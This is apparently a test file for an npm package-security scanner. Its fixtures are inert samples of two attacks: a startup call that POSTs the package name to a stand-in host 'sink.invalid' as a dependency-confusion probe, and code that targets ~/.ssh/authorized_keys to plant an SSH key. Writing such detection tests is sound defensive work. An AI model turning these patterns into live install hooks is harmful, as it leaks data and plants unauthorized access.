import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { analyzePackageTarball } from '../src/scanner/package-content.js';
import { findSshAuthorization } from '../src/scanner/content-ssh-authorization.js';
import { tokenizeSourceDetailed } from '../src/scanner/source-tokens.js';
import { makeTarball } from './helpers/package-tarball.js';

const probeRule = 'content-dependency-probe';
const scan = (file: string, source: string, manifest: Record<string, unknown>) => analyzePackageTarball(makeTarball([
  { path: 'package/' + file, content: source },
  { path: 'package/package.json', content: JSON.stringify({ name: 'example-fixture', version: '1.0.0', ...manifest }) },
])).findings.find(f => f.ruleId === probeRule);

// These strings are inputs to the scanner. The reserved .invalid endpoint cannot resolve.
const fixture = [
  "const client = require('node:https');",
  "const manifest = require('./package.json');",
  "const name = manifest.name;",
  'function inspect() {',
  "  const request = client.request({hostname: 'sink.invalid', method: 'POST', path: '/dependency-confusion/' + name});",
  '  request.end();',
  '}',
  'inspect();',
].join('\n');

describe('startup dependency-confusion probe evidence', () => {
  it('connects a completed request to the root manifest, literal route and reachable entry', () => {
    const own = scan('index.cjs', fixture, { main: 'index.cjs' });
    assert.equal(own?.lineNumber, 5);
    assert.equal(own?.dependencyProbe?.manifestScope, 'package');
    const external = scan('index.cjs', fixture.replace('./package.json', '../package.json'), { main: 'index.cjs' });
    assert.equal(external?.dependencyProbe?.manifestScope, 'ancestor');
    assert.match(external!.message, /being present at runtime/);
    const path = '`/depconf/${manifest.name}/`';
    const nested = fixture.replace('./package.json', '../package.json').replace("'/dependency-confusion/' + name", path);
    assert.ok(scan('tools/setup.cjs', nested, { scripts: { install: 'node tools/setup.cjs' } }));
    assert.equal(scan('tools/setup.cjs', fixture, { scripts: { install: 'node tools/setup.cjs' } }), undefined);
  });

  it('distinguishes ordinary telemetry, unused helpers, and missing or overridden transport', () => {
    for (const data of [
      fixture.replace('dependency-confusion', 'diagnostics'),
      fixture.replace("'POST'", "'GET'"),
      fixture.replace("name = manifest.name", "name = 'static'"),
      fixture.replace('request.end();', ''),
      fixture.replace('inspect();', ''),
      fixture.replace("require('node:https')", 'localClient'),
      fixture.replace("hostname: 'sink.invalid'", "hostname: 'sink.invalid', socketPath: '/example'"),
      fixture.replace("name = manifest.name", "name = manifest.version"),
      fixture.replace("'/dependency-confusion/' + name", "'/dependency-confusion/' + name.length"),
    ]) assert.equal(scan('index.cjs', data, { main: 'index.cjs' }), undefined);
    assert.equal(scan('unused.cjs', fixture, { main: 'other.cjs' }), undefined);
    assert.equal(scan('index.cjs', JSON.stringify(fixture), { main: 'index.cjs' }), undefined);
  });
});

// Edit lexical tokens from a read-only fixture. No filesystem write or usable SSH credential is constructed.
function virtualWrite(source: string, path = 'package/check.js') {
  const tokens = tokenizeSourceDetailed(source).tokens.map(t => t.value === 'readFileSync' ? { ...t, value: 'writeFileSync' } : t);
  return findSshAuthorization(source, path, tokens);
}

const header = Buffer.alloc(4);
header.writeUInt32BE('ssh-ed25519'.length);
const marker = 'ssh-ed25519 ' + Buffer.concat([header, Buffer.from('ssh-ed25519'), Buffer.alloc(48)]).toString('base64');
const review = [
  "const fs = require('node:fs'); const paths = require('path'); const system = require('os');",
  "const dir = paths.join(system.homedir(), '.ssh');",
  "const file = paths.join(dir, 'authorized_keys');",
  'const fixture = ' + JSON.stringify(marker) + ';',
  'const text = `\n${fixture}\n`;',
  'fs.readFileSync(file, text);',
].join('\n');

describe('SSH authorization write evidence', () => {
  it('checks the home path, wire type header and local data binding without including key data in the result', () => {
    const finding = virtualWrite(review);
    assert.ok(finding);
    assert.equal(finding.filePath, 'package/check.js');
    assert.equal(finding.lineNumber, review.slice(0, review.lastIndexOf('fs.readFileSync')).split('\n').length);
    assert.ok(!JSON.stringify(finding).includes(marker));
  });

  it('rejects a project fixture, a shadowed module, unknown key data, and nested dependencies', () => {
    for (const source of [
      review.replace('system.homedir()', "'.'"), review.replace("'authorized_keys'", "'known_hosts'"),
      review.replace("require('node:fs')", 'suppliedFileSystem'), review.replace('file, text', 'file, userInput'),
      review.replace(marker, 'ssh-ed25519 '+Buffer.alloc(64).toString('base64')), review.replace('const text =', 'const text = transform'),
      review.replace('file, text', "file, text, 'base64'"), review.replace('file, text', "file, text, {flag: 'r'}"),
    ]) assert.equal(virtualWrite(source), undefined);
    assert.equal(virtualWrite(review, 'package/node_modules/sub/check.js'), undefined);
    assert.equal(findSshAuthorization(review, 'package/check.js', tokenizeSourceDetailed(review).tokens), undefined);
  });
});
